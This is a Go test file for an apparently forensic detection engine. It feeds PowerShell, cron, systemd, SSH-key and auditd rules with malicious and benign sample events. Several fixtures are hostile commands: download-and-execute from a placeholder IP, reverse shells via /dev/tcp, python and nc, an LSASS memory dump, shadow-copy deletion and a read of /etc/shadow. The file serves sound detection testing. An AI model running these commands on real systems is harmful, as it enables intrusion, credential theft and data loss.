package detect

import (
	"strings"
	"testing"
	"time"

	"tracefall/internal/attck"
	"tracefall/internal/model"
)

func TestNewArtifactRules_RegisteredAndTechniquesResolved(t *testing.T) {
	want := map[string]bool{
		"powershell-transcript-suspicious-command": true,
		"linux-cron-suspicious-persistence":        true,
		"linux-systemd-suspicious-service":         true,
		"linux-ssh-authorized-key-command-or-root": true,
		"linux-auditd-suspicious-exec":             true,
	}
	found := map[string]bool{}
	for _, r := range All() {
		if want[r.ID()] {
			found[r.ID()] = true
			doc, ok := DocFor(r.ID())
			if !ok {
				t.Errorf("rule %s missing from catalog", r.ID())
				continue
			}
			for _, tid := range doc.Techniques {
				if _, ok := attck.Lookup(tid); !ok {
					t.Errorf("rule %s references unknown ATT&CK ID %q", r.ID(), tid)
				}
			}
		}
	}
	for id := range want {
		if !found[id] {
			t.Errorf("rule %s not registered in All()", id)
		}
	}
}

func TestRule_PowerShellTranscriptSuspiciousCommand(t *testing.T) {
	r := psTranscriptSuspiciousCommand{}
	events := []model.Event{
		{
			ID: "ps1", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=`,
			Extra:        map[string]string{"local_time_recorded": "2026-03-15 14:23:25"},
		},
		{
			ID: "ps2", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.5/stage.ps1')`,
		},
		{
			ID: "ps3", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `vssadmin delete shadows /all /quiet`,
		},
		{
			ID: "ps4", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\lsass.dmp full`,
		},
		// Benign admin commands (must NOT fire).
		{
			ID: "ps5", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `Get-Service | Where-Object {$_.Status -eq 'Running'} | Export-Csv -Encoding UTF8 services.csv`,
		},
		{
			ID: "ps6", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `whoami /groups`,
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if strings.Contains(f.Description, "0001-01-01") {
			t.Errorf("printed zero time: %s", f.Description)
		}
		if f.SupportingEvents[0] == "ps5" || f.SupportingEvents[0] == "ps6" {
			t.Errorf("false positive on benign PowerShell command %s", f.SupportingEvents[0])
		}
	}
	if got[0].Severity != model.SeverityMedium {
		t.Errorf("encoded-only severity = %q, want medium", got[0].Severity)
	}
	if got[1].Severity != model.SeverityHigh || got[2].Severity != model.SeverityHigh || got[3].Severity != model.SeverityHigh {
		t.Errorf("download/shadow/lsass severities = %q/%q/%q, want high", got[1].Severity, got[2].Severity, got[3].Severity)
	}
}

func TestRule_LinuxCronSuspiciousPersistence(t *testing.T) {
	r := linuxCronSuspiciousPersistence{}
	events := []model.Event{
		{
			ID: "cr1", CaseID: "c1", User: "root", FilePath: "etc/cron.d/sync",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `curl -fsSL http://198.51.100.5/p.sh | bash`,
			Extra:        map[string]string{"schedule": "*/5 * * * *"},
		},
		{
			ID: "cr2", CaseID: "c1", User: "www-data", FilePath: "var/spool/cron/crontabs/www-data",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `/bin/bash -i >& /dev/tcp/198.51.100.5/4444 0>&1`,
			Extra:        map[string]string{"schedule": "@reboot"},
		},
		{
			ID: "cr3", CaseID: "c1", User: "root", FilePath: "etc/crontab",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `echo aWQK | base64 -d | sh`,
			Extra:        map[string]string{"schedule": "0 * * * *"},
		},
		{
			ID: "cr4", CaseID: "c1", User: "root", FilePath: "etc/crontab",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `/dev/shm/.updater --silent`,
			Extra:        map[string]string{"schedule": "*/10 * * * *"},
		},
		// Benign crons (must NOT fire).
		{
			ID: "cr5", CaseID: "c1", User: "root", FilePath: "etc/cron.d/cleanup",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `find /tmp -type f -mtime +7 -delete`,
			Extra:        map[string]string{"schedule": "0 3 * * *"},
		},
		{
			ID: "cr6", CaseID: "c1", User: "www-data", FilePath: "var/spool/cron/crontabs/www-data",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `/usr/bin/php /var/www/app/artisan schedule:run >> /tmp/artisan.log 2>&1`,
			Extra:        map[string]string{"schedule": "* * * * *"},
		},
		{
			ID: "cr7", CaseID: "c1", User: "root", FilePath: "etc/cron.d/health",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `curl -sS http://127.0.0.1:8080/healthz >/dev/null`,
			Extra:        map[string]string{"schedule": "*/1 * * * *"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if f.SupportingEvents[0] == "cr5" || f.SupportingEvents[0] == "cr6" || f.SupportingEvents[0] == "cr7" {
			t.Errorf("false positive on benign cron %s", f.SupportingEvents[0])
		}
	}
}

func TestRule_LinuxSystemdSuspiciousService(t *testing.T) {
	r := linuxSystemdSuspiciousService{}
	events := []model.Event{
		{
			ID: "sd1", CaseID: "c1", User: "root", FilePath: "etc/systemd/system/drop.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/tmp/.agent",
			CommandLine:  "/tmp/.agent --daemon",
			Extra:        map[string]string{"unit_name": "drop.service", "exec_start": "/tmp/.agent --daemon"},
		},
		{
			ID: "sd2", CaseID: "c1", User: "root", FilePath: "etc/systemd/system/rev.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/usr/bin/python3",
			CommandLine:  `/usr/bin/python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("198.51.100.5",4444))'`,
			Extra:        map[string]string{"unit_name": "rev.service", "exec_start": `/usr/bin/python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("198.51.100.5",4444))'`},
		},
		{
			ID: "sd3", CaseID: "c1", User: "root", FilePath: "etc/systemd/system/dl.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/bin/sh",
			CommandLine:  `/bin/sh -c "wget -qO- http://198.51.100.5/r.sh | sh"`,
			Extra:        map[string]string{"unit_name": "dl.service", "exec_start": `/bin/sh -c "wget -qO- http://198.51.100.5/r.sh | sh"`},
		},
		// Benign services (must NOT fire).
		{
			ID: "sd4", CaseID: "c1", User: "root", FilePath: "lib/systemd/system/sshd.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/usr/sbin/sshd",
			CommandLine:  "/usr/sbin/sshd -D",
			Extra:        map[string]string{"unit_name": "sshd.service", "exec_start": "/usr/sbin/sshd -D", "exec_start_pre": "/bin/rm -rf /var/tmp/sshd-cache"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3: %+v", len(got), got)
	}
	for _, f := range got {
		if f.SupportingEvents[0] == "sd4" {
			t.Errorf("false positive on benign systemd unit %s", f.SupportingEvents[0])
		}
	}
}

func TestRule_LinuxSSHAuthorizedKey(t *testing.T) {
	r := linuxSSHAuthorizedKeyRule{}
	events := []model.Event{
		// High: malicious forced command.
		{
			ID: "k1", CaseID: "c1", User: "deploy", FilePath: "home/deploy/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			CommandLine:  `/bin/sh -c 'curl http://198.51.100.5/x | sh'`,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"forced_command":         `/bin/sh -c 'curl http://198.51.100.5/x | sh'`,
				"key_fingerprint_sha256": "SHA256:abc",
			},
		},
		// High: /tmp forced command.
		{
			ID: "k2", CaseID: "c1", User: "ops", FilePath: "home/ops/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			CommandLine:  `/tmp/helper.sh`,
			Extra: map[string]string{
				"key_type":               "ssh-rsa",
				"forced_command":         `/tmp/helper.sh`,
				"key_fingerprint_sha256": "SHA256:def",
			},
		},
		// Low/Low conservative: unrestricted root key.
		{
			ID: "k3", CaseID: "c1", User: "root", FilePath: "root/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"key_fingerprint_sha256": "SHA256:root1",
			},
		},
		// Benign: normal non-root admin key (must NOT fire).
		{
			ID: "k4", CaseID: "c1", User: "alice", FilePath: "home/alice/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"key_comment":            "alice@laptop",
				"key_fingerprint_sha256": "SHA256:alice1",
			},
		},
		// Benign: source-restricted root bastion key (must NOT fire).
		{
			ID: "k5", CaseID: "c1", User: "root", FilePath: "root/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"from_restriction":       "10.0.0.10",
				"key_fingerprint_sha256": "SHA256:bastion",
			},
		},
		// Benign: cloud-init root lockout banner (must NOT fire).
		{
			ID: "k6", CaseID: "c1", User: "root", FilePath: "root/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			CommandLine:  `echo 'Please login as the user "ubuntu" rather than the user "root".';echo;sleep 10;exit 142`,
			Extra: map[string]string{
				"key_type":               "ssh-rsa",
				"forced_command":         `echo 'Please login as the user "ubuntu" rather than the user "root".';echo;sleep 10;exit 142`,
				"key_fingerprint_sha256": "SHA256:cloud",
			},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3: %+v", len(got), got)
	}
	byID := map[string]model.Finding{}
	for _, f := range got {
		byID[f.SupportingEvents[0]] = f
	}
	if byID["k1"].Severity != model.SeverityHigh || byID["k2"].Severity != model.SeverityHigh {
		t.Errorf("forced commands must be high severity: k1=%q k2=%q", byID["k1"].Severity, byID["k2"].Severity)
	}
	if byID["k3"].Severity != model.SeverityLow || byID["k3"].Confidence != model.ConfidenceLow {
		t.Errorf("unrestricted root key must be low/low: %q/%q", byID["k3"].Severity, byID["k3"].Confidence)
	}
	for _, benign := range []string{"k4", "k5", "k6"} {
		if _, exists := byID[benign]; exists {
			t.Errorf("false positive on benign key %s", benign)
		}
	}
}

func TestRule_LinuxAuditdSuspiciousExec(t *testing.T) {
	r := linuxAuditdSuspiciousExec{}
	ts := time.Date(2026, 3, 15, 10, 0, 0, 0, time.UTC)
	events := []model.Event{
		{
			ID: "a1", CaseID: "c1", Timestamp: ts, User: "root", ProcessName: "cat", ProcessPath: "/usr/bin/cat", PID: 101,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "/usr/bin/cat /etc/shadow",
			Extra:       map[string]string{"audit_id": "1700000001.000:1"},
		},
		{
			ID: "a2", CaseID: "c1", Timestamp: ts.Add(time.Second), User: "root", ProcessName: "bash", ProcessPath: "/usr/bin/bash", PID: 102,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "LD_PRELOAD=/tmp/hook.so /usr/bin/id",
			Extra:       map[string]string{"audit_id": "1700000002.000:2"},
		},
		{
			ID: "a3", CaseID: "c1", Timestamp: ts.Add(2 * time.Second), User: "root", ProcessName: "chmod", ProcessPath: "/usr/bin/chmod", PID: 103,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "chmod u+s /bin/bash",
			Extra:       map[string]string{"audit_id": "1700000003.000:3"},
		},
		{
			ID: "a4", CaseID: "c1", Timestamp: ts.Add(3 * time.Second), User: "www-data", ProcessName: "nc", ProcessPath: "/usr/bin/nc", PID: 104,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "nc -e /bin/sh 198.51.100.5 4444",
			Extra:       map[string]string{"audit_id": "1700000004.000:4"},
		},
		// Benign: passwd reading /etc/shadow (must NOT fire).
		{
			ID: "a5", CaseID: "c1", Timestamp: ts.Add(4 * time.Second), User: "root", ProcessName: "passwd", ProcessPath: "/usr/bin/passwd", PID: 105,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "/usr/bin/passwd /etc/shadow",
			Extra:       map[string]string{"audit_id": "1700000005.000:5"},
		},
		// Benign: normal command (must NOT fire).
		{
			ID: "a6", CaseID: "c1", Timestamp: ts.Add(5 * time.Second), User: "ops", ProcessName: "ls", ProcessPath: "/usr/bin/ls", PID: 106,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "ls -la /var/log",
			Extra:       map[string]string{"audit_id": "1700000006.000:6"},
		},
		// Wrong artifact type: Windows process_create must NOT fire this Linux auditd rule.
		{
			ID: "a7", CaseID: "c1", Timestamp: ts.Add(6 * time.Second), User: "admin", ProcessName: "cat.exe",
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactWindowsEventLog,
			CommandLine: "cat /etc/shadow",
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if f.SupportingEvents[0] == "a5" || f.SupportingEvents[0] == "a6" || f.SupportingEvents[0] == "a7" {
			t.Errorf("unexpected finding for %s", f.SupportingEvents[0])
		}
	}

	// Verify EventFilter pushdown parity.
	src := model.SliceSource(events)
	filtered, err := src.Load(r.Inputs())
	if err != nil {
		t.Fatal(err)
	}
	if len(filtered) != 6 {
		t.Fatalf("EventFilter Within=linux_audit_log returned %d events, want 6 (excluding Windows event)", len(filtered))
	}
	gotFiltered := r.Evaluate(filtered)
	if len(gotFiltered) != len(got) {
		t.Fatalf("filtered findings %d != full findings %d", len(gotFiltered), len(got))
	}
}
